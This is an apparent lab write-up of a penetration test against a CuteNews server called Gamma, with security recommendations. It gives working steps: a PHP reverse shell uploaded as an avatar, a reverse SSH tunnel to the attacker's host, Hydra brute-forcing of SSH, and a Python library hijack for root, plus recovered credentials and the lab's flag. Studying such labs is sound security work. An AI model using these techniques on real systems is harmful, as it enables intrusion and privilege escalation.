# Gamma – Cybersecurity Lab

## 📌 Overview

Gamma is a Linux penetration testing lab focused on internal network pivoting, web application enumeration, file upload vulnerabilities, reverse shell access, SSH tunnelling, password auditing, and Linux privilege escalation.

The assessment begins by accessing an internal network through the Kwibi machine. After reaching Gamma, the CuteNews application is enumerated and exploited through an insecure avatar upload feature to obtain a reverse shell as `www-data`.

Further enumeration reveals an SSH service bound to localhost. A reverse SSH tunnel is established to access the service, and Hydra is used to identify valid SSH credentials. Finally, a writable Python standard library module is abused through a sudo-permitted Python script to obtain root access.

## 🎯 Objectives

- Understand internal network pivoting and routing.
- Enumerate services on an internal Linux host.
- Identify web application directories and functionality.
- Exploit an insecure file upload vulnerability.
- Obtain a reverse shell.
- Establish a reverse SSH tunnel.
- Perform SSH password auditing using Hydra.
- Identify insecure sudo permissions.
- Exploit a writable Python library module for privilege escalation.
- Retrieve the final flag.

## 🖥️ Lab Information

| Category | Details |
|---|---|
| Machine Name | Gamma |
| Target IP | `10.10.10.16` |
| Hostname | Gamma |
| Operating System | Linux – Ubuntu 14.04 |
| Kernel | `3.16.0-30-generic` |
| Network Access | Internal network through Kwibi |
| Pivot Machine | Kwibi – `10.0.0.240` |
| Attacker IP | `10.0.0.64` |
| Web Server | Apache 2.4.7 |
| Web Application | CuteNews |
| Initial Shell | `www-data` |
| User Access | `ratan` |
| Final Access | `root` |

## 🛠️ Tools Used

- Kali Linux
- Nmap
- DIRB
- Netcat
- Hydra
- SSH
- Python 3.4
- Linux command-line utilities

## 🔍 Methodology

### 1. Internal Network Pivoting

The Gamma machine is located in an internal network (`10.10.10.0/24`) that is reachable through the Kwibi machine.

Kwibi has two network interfaces:

- `eth0` – External network interface.
- `eth1` – Internal network interface (`10.10.10.5/24`).

IP forwarding and iptables rules are configured on Kwibi to route traffic between the networks.

A route is added on the attacking machine through Kwibi:

```bash
sudo ip route add 10.10.10.0/24 via 10.0.0.240
```

Verify the route:

```bash
ip route get 10.10.10.9
```

Test connectivity to an internal host:

```bash
ping -c 4 10.10.10.9
```

This confirms that the internal network is reachable through the pivot machine.

### 2. Port Scanning and Service Enumeration

Nmap is used to identify open ports and services on Gamma:

```bash
nmap 10.10.10.16 -sV -Pn
```

**Finding:**

| Port | Service | Version |
|---|---|---|
| 80 | HTTP | Apache 2.4.7 (Ubuntu) |

The web server displays a page titled **Please Login / CuteNews**, indicating that the target is running the CuteNews content management system.

### 3. Web Directory Enumeration

DIRB is used to discover hidden directories and files:

```bash
dirb http://10.10.10.16/
```

The enumeration identifies directories including:

- `/core/`
- `/docs/`
- `/skins/`
- `/uploads/`

The CuteNews login page is also accessed through the browser.

### 4. CuteNews Account Registration

The application provides a self-registration feature.

A new account is created to obtain an authenticated session and access the dashboard.

After logging in, the dashboard provides a **Personal Options** section containing profile settings and an avatar upload field.

### 5. Reverse Shell Preparation and File Upload

A PHP reverse shell is prepared using the PentestMonkey PHP reverse shell script.

The callback configuration is set to the attacking machine:

- Attacker IP: `10.0.0.64`
- Listener Port: `9090`

A Netcat listener is started:

```bash
nc -lvnp 9090
```

The PHP reverse shell is uploaded through the CuteNews avatar upload functionality.

The uploaded file is accessible from the `/uploads/` directory. The screenshot on page 7 confirms the uploaded filename:

`avatar_admin11_shell1.php`

Accessing the uploaded PHP file triggers the reverse shell and provides a connection to the target as `www-data`.

### 6. Initial Shell Enumeration

After obtaining the reverse shell, the current user and listening services are examined.

```bash
whoami
```

```bash
netstat -tulnp
```

The service enumeration shows that MySQL (3306) and SSH (22) are bound to localhost.

This means these services are not directly exposed externally and require a tunnel to access them from the attacking machine.

### 7. Reverse SSH Tunnelling

A reverse SSH tunnel is established from Gamma to the attacking machine.

Command executed from the Gamma shell:

```bash
ssh -N -R 2222:127.0.0.1:22 kali@10.0.0.64
```

This forwards the target's localhost SSH service to port `2222` on the attacking machine.

Verify the forwarded port:

```bash
netstat -tulnp
```

The attacking machine can now reach Gamma's SSH service through:

```bash
127.0.0.1:2222
```

### 8. SSH Credential Discovery Using Hydra

The `/etc/passwd` file is examined to identify normal user accounts.

The account `ratan` is identified as a potential SSH login target.

Hydra is used against the reverse tunnel endpoint with the RockYou wordlist:

```bash
hydra -l ratan -P /usr/share/wordlists/rockyou.txt ssh://127.0.0.1:2222
```

**Recovered credentials:**

| Username | Password |
|---|---|
| ratan | patricia |

The credentials provide SSH access to Gamma as `ratan`.

### 9. Sudo Permission Enumeration

After logging in as `ratan`, sudo permissions are checked:

```bash
sudo -l
```

The output shows that the user can execute the following command as root without a password:

```bash
(root) NOPASSWD: /usr/bin/python3.4 /opt/encode.py
```

This indicates that the Python script can be executed with root privileges.

### 10. Python Library Enumeration

The Python script and its dependencies are investigated.

The following file is identified:

```bash
/usr/lib/python3.4/base64.py
```

Its permissions indicate that it is writable by the current user.

Because the permitted Python script imports the `base64` module, modifying this library can cause attacker-controlled code to execute when Python imports it.

### 11. Privilege Escalation

The writable `base64.py` module is modified so that it executes commands to set the process UID to 0 and launch a privileged Bash shell.

The payload shown in the lab:

```python
import os
os.setuid(0)
os.execl("/bin/bash", "bash", "-p")
```

The permitted sudo command is then executed:

```bash
sudo /usr/bin/python3.4 /opt/encode.py
```

Because the Python interpreter runs with root privileges and imports the modified module, the payload executes and provides a root shell.

Verify access:

```bash
whoami
```

Expected result:

```text
root
```

### 12. Flag Retrieval

After obtaining root access, navigate to the root directory:

```bash
cd /root
ls
```

Read the flag:

```bash
cat flag.txt
```

**Final Flag:**

```text
60fcc5c782b4e8a85863d9605fada7fd
```

## 🔐 Key Findings

| Finding | Description |
|---|---|
| Internal Network Exposure | Internal systems were reachable through the Kwibi pivot machine. |
| Insecure File Upload | CuteNews avatar upload allowed a PHP reverse shell to be uploaded and executed. |
| Localhost-Only SSH | SSH was bound to localhost, requiring reverse tunnelling for remote access. |
| Weak SSH Password | Hydra identified the password for the `ratan` account. |
| Insecure Sudo Configuration | The user could execute a Python script as root without a password. |
| Writable Python Library | The `base64.py` module was writable and imported by the privileged Python process. |
| Root Privilege Escalation | The modified module executed code with root privileges. |

## 🧠 Skills Learned

- Internal network pivoting and routing.
- IP forwarding and iptables concepts.
- Nmap service enumeration.
- Web directory discovery using DIRB.
- CuteNews application enumeration.
- File upload vulnerability exploitation.
- PHP reverse shell handling.
- Netcat listener configuration.
- Reverse SSH tunnelling.
- SSH password auditing using Hydra.
- Linux user and permission enumeration.
- Sudo misconfiguration analysis.
- Python module import behavior.
- Linux privilege escalation.
- Post-exploitation and flag retrieval.

## 📸 Screenshots

Suggested screenshot organization:

```text
Gamma/
├── 01-kwibi-pivoting.png
├── 02-internal-network-route.png
├── 03-nmap-scan.png
├── 04-dirb-enumeration.png
├── 05-cutenews-login.png
├── 06-user-registration.png
├── 07-cutenews-dashboard.png
├── 08-php-reverse-shell.png
├── 09-avatar-upload.png
├── 10-www-data-shell.png
├── 11-local-service-enumeration.png
├── 12-reverse-ssh-tunnel.png
├── 13-ssh-port-forwarding.png
├── 14-hydra-ssh-credentials.png
├── 15-sudo-permissions.png
├── 16-writable-base64-module.png
├── 17-python-privilege-escalation.png
└── 18-root-flag.png
```

## ⚠️ Security Recommendations

- Restrict access to internal network segments using appropriate firewall rules.
- Validate uploaded files by checking their content and file signatures, not only their extensions.
- Prevent execution of uploaded files in web-accessible directories.
- Use strong, unique passwords and enforce account lockout or rate limiting.
- Restrict SSH access to trusted interfaces and networks.
- Apply least-privilege sudo permissions.
- Ensure system libraries and Python modules are owned by trusted administrative accounts and are not writable by unprivileged users.
- Keep operating systems, web applications, and dependencies updated.

## 📁 Repository Structure

```text
Gamma/
├── README.md
├── gamma.pdf
└── Screenshots/
    ├── 01-kwibi-pivoting.png
    ├── 02-internal-network-route.png
    ├── 03-nmap-scan.png
    └── ...
```

## 👨‍💻 Author

**Kiran Ginjupalli**

Aspiring Cybersecurity Professional | VAPT | Linux Security

GitHub: [gkiran0](https://github.com/gkiran0)

## ⚖️ Disclaimer

This documentation is prepared for educational purposes and authorized cybersecurity lab practice only. The techniques demonstrated should only be used in systems and environments where explicit permission has been granted.
